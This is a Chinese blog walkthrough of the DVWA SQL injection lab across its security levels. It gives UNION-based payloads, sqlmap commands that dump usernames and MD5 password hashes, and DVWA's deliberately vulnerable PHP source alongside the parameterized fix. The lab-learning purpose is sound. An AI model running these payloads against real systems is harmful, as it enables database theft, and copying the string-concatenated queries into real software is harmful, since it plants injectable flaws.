---
title: "网络安全 DVWA通关指南 SQL Injection(SQL注入)"
description: "DVWA SQL Injection(SQL注入) 的通关记录，包含漏洞原理、利用步骤、Payload 说明与防御要点。"
date: 2024-09-20 12:25:03
category: "DVWA靶场"
categories: 
  - "DVWA靶场"
tags:
- "Web安全"
- "SQL注入"
- "网络安全"
- "数据库"
- "DVWA"
---

## DVWASQLInjection

![DVWA 通关指南封面：灰底上的 DVWA 标志](/images/blog/blog-232c9d97d5fd.webp)





---

参考文献

- [WEB 安全靶场通关指南](https://www.cnblogs.com/linfangnan/p/13994655.html#dvwa-%E9%9D%B6%E5%9C%BA)



---

> **SQL注入漏洞基本原理** 
> 
> Web应用程序对用户输入的数据校验处理不严或者根本没有校验，致使用户可以拼接执行SQL命令。
> 
> 可能导致数据泄露或数据破坏，缺乏可审计性，甚至导致完全接管主机。
> 
> **根据注入技术分类有以下五种：** 
> 
> > 布尔型盲注：根据返回页面判断条件真假
> > 
> > 时间型盲注：用页面返回时间是否增加判断是否存在注入
> > 
> > 基于错误的注入：页面会返回错误信息
> > 
> > 联合查询注入：可以使用union的情况下
> > 
> > 堆查询注入：可以同时执行多条语句
> 
> **防御方法** 
> 
> 使用参数化查询。
> 
> 数据库服务器不会把参数的内容当作 `SQL` 指令的一部分来拼接执行；
> 
> 而是在数据库完成 `SQL` 指令的编译后才套用参数运行(预编译)。
> 
> 避免数据变成代码被执行，时刻分清代码和数据的界限。

### Low

**一、判断提交方式** 

在User ID中输入数字1，提交后发现，在URL地址栏出现了提交的参数，由此可以判断提交方式为get方式。

提问：get和post提交方式对SQL注入的实施有什么影响？

 ![地址栏为 ?id=1&Submit=Submit，页面回显 ID:1、First name: admin](/images/blog/blog-2d6a73545850.webp)

**二、判断服务器处理类型（数字型或字符型）** 

加单引号，提交 `1'` ，出现报错信息，显示多出一个单引号，可以确定为字符型注入

 ![输入单引号后页面报 SQL syntax 错误，说明存在注入点](/images/blog/blog-9b994cf9a5cf.webp)

**三、判断注入点** 

提交 `1' or 1=1#` 语句，结果返回了全部的内容，可以判断存在注入点

```sql
1' or 1=1#
```

 ![输入 1' or 1=1# 后一次回显出全部 5 个用户](/images/blog/blog-76d9ab4c6f19.webp)

**四、判断列数** 

使用 `order by` 语句判断目标数据库表中的列数，依次提交 `1' order by 1#` 语句，数字从大到小，当出现报错信息后确定列数。

```sql
1' order by 1#
1' order by 2#
1' order by 3# 
```

 ![输入 1' order by 1#，回显正常](/images/blog/blog-fc5782017bbf.webp)

 ![输入 1' order by 2#，回显同样正常](/images/blog/blog-e083d3dbfe30.webp)

 ![order by 3# 报 Unknown column '3'，据此确定只有 2 列](/images/blog/blog-273511a1361d.webp)

当提交 `1' order by 3#` 时出现报错信息，说明目标数据库表中的列数为2

**五、提取库名、表名、字段名、值** 

1、提取库名

依据前一步得到的列数构建注入语句，得到数据库名dvwa

```sql
1' union select 1,database()#
```

 ![union select 1,database() 回显出当前库名 dvwa](/images/blog/blog-821350d14e0b.webp)

2、提取表名

通过注入攻击来获取名为’dvwa’的数据库中的所有表名

```sql
1' union select 1,table_name from information_schema.tables where table_schema='dvwa'#

//information_schema 是一个特殊的系统数据库，其中包含了所有用户创建的数据库以及这些数据库中的表的信息。tables 表提供了关于所有表的详细信息，如表名、表类型等。
//"1,table_name"中的'1'是一个占位符，用于模拟与原始查询返回相同数量的列，以便UNION操作成功执行。
```

当提交注入语句时，可能出现如下错误信息：

```
Illegal mix of collations for operation 'UNION'
```

 ![直接 union 查表名报 Illegal mix of collations](/images/blog/blog-e8e8d89b237d.webp)

这是由于MySQL在执行 `UNION` 操作时遇到的不同字符集之间的冲突报错。

解决方法：打开CMD，登录MySQL的dvwa数据库，修改first_name和last_name字段的字符集

```mysql
alter table users modify first_name varchar(15) character set utf8 collate utf8_general_ci;
alter table users modify last_name varchar(15) character set utf8 collate utf8_general_ci;
//将first_name和last_name字段的字符集都设置为了utf8，并指定了排序规则为utf8_general_ci
```

修改完毕后，命令执行成功

 ![改用 information_schema.tables 查出 guestbook 与 users 两张表](/images/blog/blog-f2d131020491.webp)

3、提取字段名

通过注入攻击获取数据库中特定表（本例中为 `users` 表）的所有字段名。

```sql
1' union select 1,column_name from information_schema.columns where table_name='users'#
```

 ![查 users 表字段，红框标出 user 与 password 两列](/images/blog/blog-f2672b8b916b.webp)

4、提取值

从数据库表 `users` 中提取 `user` 和 `password` 字段的数据

```sql
1' union select user,password from users#
```

执行命令出现同样的字符编码问题，解决方法还是修改字段的字符集

 ![未加 0x 前缀的同类查询再次报 collations 错误](/images/blog/blog-826974eea8c4.webp)

```mysql
alter table users modify user varchar(15) character set utf8 collate utf8_general_ci;
alter table users modify password varchar(50) character set utf8 collate utf8_general_ci;
```

执行成功得到用户和密码的数据，密码为32位小写MD5，可以通过 [在线工具](https://www.cmd5.com/default.aspx) 解密

 ![union select user,password from users 回显账号与 32 位 MD5](/images/blog/blog-afbf5a3c93e7.webp)

 ![在线 MD5 查询：5f4dcc3b3baa765d61d8327deb882cf99 解出 password](/images/blog/blog-b97bc54c82fd.webp)

**六、SQLmap工具使用** 

```
sqlmap -u "http://dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" --cookie "PHPSESSID=265uqla8dabr5jt04llgsk4sc9; security=low"
```

 ![地址栏显示 id=1&Submit=Submit#（红框），页面正常回显](/images/blog/blog-710e39481ded.webp)

 ![Firefox 网络面板，红框标出 Cookie 里的 PHPSESSID 与 security=low](/images/blog/blog-5debbfa66e6c.webp)

 ![sqlmap 识别后端为 MySQL 5.6，并提示连接被目标强制关闭后重试](/images/blog/blog-3b788c58b472.webp)

1、提取库名

```
sqlmap -u "http://dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" --cookie "PHPSESSID=265uqla8dabr5jt04llgsk4sc9; security=low" --dbs
```

 ![sqlmap 列出 5 个数据库：dvwa、information_schema、mysql、performance_schema、sys](/images/blog/blog-56d2574fc1c5.webp)

2、提取表名

```
sqlmap -u "http://dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" --cookie "PHPSESSID=265uqla8dabr5jt04llgsk4sc9; security=low" -D dvwa --tables
```

 ![sqlmap 列出 dvwa 库的 2 张表：guestbook、users](/images/blog/blog-c7f5c85cc060.webp)

3、提取字段名

```
sqlmap -u "http://dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" --cookie "PHPSESSID=265uqla8dabr5jt04llgsk4sc9; security=low" -D dvwa -T users --columns
```

 ![sqlmap 列出 users 表的 8 个字段及类型](/images/blog/blog-9c2da7c5b139.webp)

4、提取值

```
sqlmap -u "http://dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" --cookie "PHPSESSID=i0ssj777jur6gqb9af6bd111tn; security=low" --batch -D dvwa -T users -C user,password --dump
```

 ![sqlmap dump 出 users 表的 5 条账号密码，并附上解出的明文](/images/blog/blog-483ca3770c5d.webp)

**七、分析后台脚本** 

```php+HTML
<?php

if( isset( $_REQUEST[ 'Submit' ] ) ) {
	// Get input
	$id = $_REQUEST[ 'id' ];

	// Check database
	$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
	$result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) or die( '<pre>' . ((is_object($GLOBALS["___mysqli_ston"])) ? mysqli_error($GLOBALS["___mysqli_ston"]) : (($___mysqli_res = mysqli_connect_error()) ? $___mysqli_res : false)) . '</pre>' );

	// Get results
	while( $row = mysqli_fetch_assoc( $result ) ) {
		// Get values
		$first = $row["first_name"];
		$last  = $row["last_name"];

		// Feedback for end user
		$html .= "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
	}

	mysqli_close($GLOBALS["___mysqli_ston"]);
}

?>
```

```php+HTML
<?php

// 检查是否有"Submit"按钮被点击
if( isset( $_REQUEST[ 'Submit' ] ) ) {
        // 获取用户输入的ID
        $id = $_REQUEST[ 'id' ];

        // 构建SQL查询语句
        $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
        // 执行SQL查询
        $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) or die( '<pre>' . ((is_object($GLOBALS["___mysqli_ston"])) ? mysqli_error($GLOBALS["___mysqli_ston"]) : (($___mysqli_res = mysqli_connect_error()) ? $___mysqli_res : false)) . '</pre>' );
    
        // 处理查询结果
        while( $row = mysqli_fetch_assoc( $result ) ) {
                // 获取查询结果中的名字和姓氏
                $first = $row["first_name"];
                $last  = $row["last_name"];
    
                // 拼接输出结果
                $html .= "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
        }
    
        // 关闭数据库连接
        mysqli_close($GLOBALS["___mysqli_ston"]);

}

?>
```

### Medium

1、修改电脑代理服务器IP设置为127.0.0.1，端口设置为8888，Bur调整代理参数与电脑代理一致

 ![Edge 设置 → 系统，红框标出「打开计算机的代理设置」](/images/blog/blog-d12441e74bc7.webp)

 ![Windows 手动代理改为 127.0.0.1:8888](/images/blog/blog-cc4c2a5a695f.webp)

 ![Burp 添加代理监听，Bind port 填 8888（红框）](/images/blog/blog-abe4eef259a9.webp)

2、在DVWA中尝试提交一个ID，在BurpSuite的repeater中查看捕获到的提交信息。使用BurpSuite的repeater模块可以重复发送数据，查看返回数据。

 ![DVWA 下拉框选中 4 号用户](/images/blog/blog-44294f7c9e4f.webp)

 ![Burp 拦截到 POST 请求，红框为 id=4&Submit=Submit](/images/blog/blog-ad794eb5de7c.webp)

 ![Burp 右键菜单里选择 Send to Repeater](/images/blog/blog-28217297eaa3.webp)

 ![Repeater 中把 id 改为 1，页面回显 Pablo](/images/blog/blog-f07d7c15b0e2.webp)

3、确认列数

```
4 order by 1#
4 order by 2#
4 order by 3#
```

 ![Repeater 提交 id=4 order by 1#，页面正常返回](/images/blog/blog-2d1ea3776d3e.webp)

 ![Repeater 提交 order by 3#，响应报 Unknown column '3'](/images/blog/blog-510ace274df8.webp)

4、库、表、字段、值

```
4 union select 1,database()#
//得到库名
4 union select 1,table_name from information_schema.tables where table_schema=0x64767761#
//得到表名
4 union select 1,column_name from information_schema.columns where table_schema=0x64767761 and table_name=0x7573657273#
//得到字段
4 union select user,password from users#
//得到值
```

提取库名

```
4 union select 1,database()#
```

 ![Repeater 提交 union select 1,database()，红框回显 dvwa](/images/blog/blog-8daa3bf607eb.webp)

提取表名

注入语句发现单引号被转义，使用BurpSuite的Decoder模块，将 `'dvwa'` 转为16进制，自行添加 `0x` 

```
4 union select 1,table_name from information_schema.tables where table_schema='dvwa'#
4 union select 1,table_name from information_schema.tables where table_schema=0x64767761#
```

 ![直接写 'dvwa' 被引号转义，响应报语法错误](/images/blog/blog-267fc140a0f5.webp)

 ![Burp Decoder 把 dvwa 转成 ASCII Hex：6476776a](/images/blog/blog-d857f630d1b7.webp)

 ![用 0x6476776a 代替 'dvwa'，成功查出 guestbook 与 users（红框）](/images/blog/blog-b5ebd98e61b6.webp)

提取字段名

```
4 union select 1,column_name from information_schema.columns where table_schema=0x64767761 and table_name=0x7573657273#
```

 ![同样用 0x6476776a 查字段，红框标出 user、password](/images/blog/blog-d0a8365c1af3.webp)

提取user、password的值

```
4 union select user,password from users#
```

 ![Repeater 里 union select user,password，响应只回显一列 MD5（红框）](/images/blog/blog-5dc5414a1fe6.webp)

SQLmap工具使用

将第一步抓到的数据保存在桌面，命名为1.txt文件

 ![记事本里保存的原始请求头，其中 security=medium](/images/blog/blog-5e9ab1b87229.webp)

使用 `-r` 参数指定文件路径。

```
sqlmap -r C:\Users\yuexuan\Desktop\1.txt  --cookie "PHPSESSID=ef4ln5lm529kdmhri3meltn9lk; security=medium" --batch --dbs
// -r REQUESTFILE      从文件中读取 HTTP 请求
```

 ![sqlmap 在 medium 级别下同样列出 5 个数据库](/images/blog/blog-d2ab74e77ff7.webp)

操作步骤与前面一致，最后得到user、password数据

```
sqlmap -r C:\Users\yuexuan\Desktop\1.txt  --cookie "PHPSESSID=ef4ln5lm529kdmhri3meltn9lk; security=medium" --batch -D dvwa -T users -C user,password --dump
```

 ![sqlmap dump 出 users 表 5 条记录](/images/blog/blog-68d0ebe3ab7e.webp)

```php
<?php

if( isset( $_POST[ 'Submit' ] ) ) {
	// Get input
	$id = $_POST[ 'id' ];

	$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
    //ysqli_real_escape_string() 函数转义在 SQL 语句中使用的字符串中的特殊字符。
    //在以下字符前添加反斜线：\x00、\n、\r、\、'、" 和 \x1a.

	$query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
	$result = mysqli_query($GLOBALS["___mysqli_ston"], $query) or die( '<pre>' . mysqli_error($GLOBALS["___mysqli_ston"]) . '</pre>' );

	// Get results
	while( $row = mysqli_fetch_assoc( $result ) ) {
		// Display values
		$first = $row["first_name"];
		$last  = $row["last_name"];

		// Feedback for end user
		$html .= "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
	}

}

// This is used later on in the index.php page
// Setting it here so we can close the database connection in here like in the rest of the source scripts
$query  = "SELECT COUNT(*) FROM users;";
$result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) or die( '<pre>' . ((is_object($GLOBALS["___mysqli_ston"])) ? mysqli_error($GLOBALS["___mysqli_ston"]) : (($___mysqli_res = mysqli_connect_error()) ? $___mysqli_res : false)) . '</pre>' );
$number_of_rows = mysqli_fetch_row( $result )[0];

mysqli_close($GLOBALS["___mysqli_ston"]);
?>
```

### High

1、点击链接弹出小窗，提交1，使用BurpSuite抓包。

 ![点击 here to change your ID，弹出输入 Session ID 的小窗](/images/blog/blog-0db5bb0ab681.webp)

 ![Burp 拦截 session-input.php 的 POST 请求，Cookie 中 security=high](/images/blog/blog-cd83e5f9982b.webp)

尝试放包，回显信息出现在原页面

 ![改包后页面按 Session ID 回显出 admin](/images/blog/blog-c70db69d0681.webp)

2、注入方式与Low、Medium级别一致，最后得到user、password数据

```
1' union select user,password from users#
```

 ![high 级别下用 1' union select user,password 仍能拿到整列 MD5](/images/blog/blog-b1e10a980329.webp)

SQLmap工具使用

因为提交数据与回显数据的页面不同，所以需要添加第二个回显地址。将第一步抓到的数据保存在桌面，命名为1.txt文件，使用 `-r` 参数指定文件路径。 `--second-url` 参数指定会先页面URL。

```
sqlmap -r C:\Users\yuexuan\Desktop\1.txt --second-url "http://dvwa/vulnerabilities/sqli/" --cookie "PHPSESSID=ef4ln5lm529kdmhri3meltn9lk; security=high" --batch --dbs
```

 ![sqlmap 列出 6 个数据库，比之前多出 pikachu](/images/blog/blog-5d0f543309ad.webp)

操作步骤与前面一致，最后得到user、password数据

```
sqlmap -r C:\Users\yuexuan\Desktop\1.txt --second-url "http://dvwa/vulnerabilities/sqli/" --cookie "PHPSESSID=ef4ln5lm529kdmhri3meltn9lk; security=high" --batch -D dvwa -T users -C user,password --dump
```

 ![sqlmap dump users 表，结果与前一级别一致](/images/blog/blog-89bffc91494a.webp)

```php
<?php

if( isset( $_SESSION [ 'id' ] ) ) {
	// Get input
	$id = $_SESSION[ 'id' ];

	// Check database
	$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
	$result = mysqli_query($GLOBALS["___mysqli_ston"], $query ) or die( '<pre>Something went wrong.</pre>' );

	// Get results
	while( $row = mysqli_fetch_assoc( $result ) ) {
		// Get values
		$first = $row["first_name"];
		$last  = $row["last_name"];

		// Feedback for end user
		$html .= "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
	}

	((is_null($___mysqli_res = mysqli_close($GLOBALS["___mysqli_ston"]))) ? false : $___mysqli_res);		
}

?>
```

### Impossible

```php
<?php

if( isset( $_GET[ 'Submit' ] ) ) {
    // Check Anti-CSRF token
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

    // Get input
    $id = $_GET[ 'id' ];

    // Was a number entered?
    if(is_numeric( $id )) {
       // Check the database
       $data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
       $data->bindParam( ':id', $id, PDO::PARAM_INT );
       $data->execute();
       $row = $data->fetch();

       // Make sure only 1 result is returned
       if( $data->rowCount() == 1 ) {
          // Get values
          $first = $row[ 'first_name' ];
          $last  = $row[ 'last_name' ];

          // Feedback for end user
          $html .= "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
       }
    }
}

// Generate Anti-CSRF token
generateSessionToken();

?>
```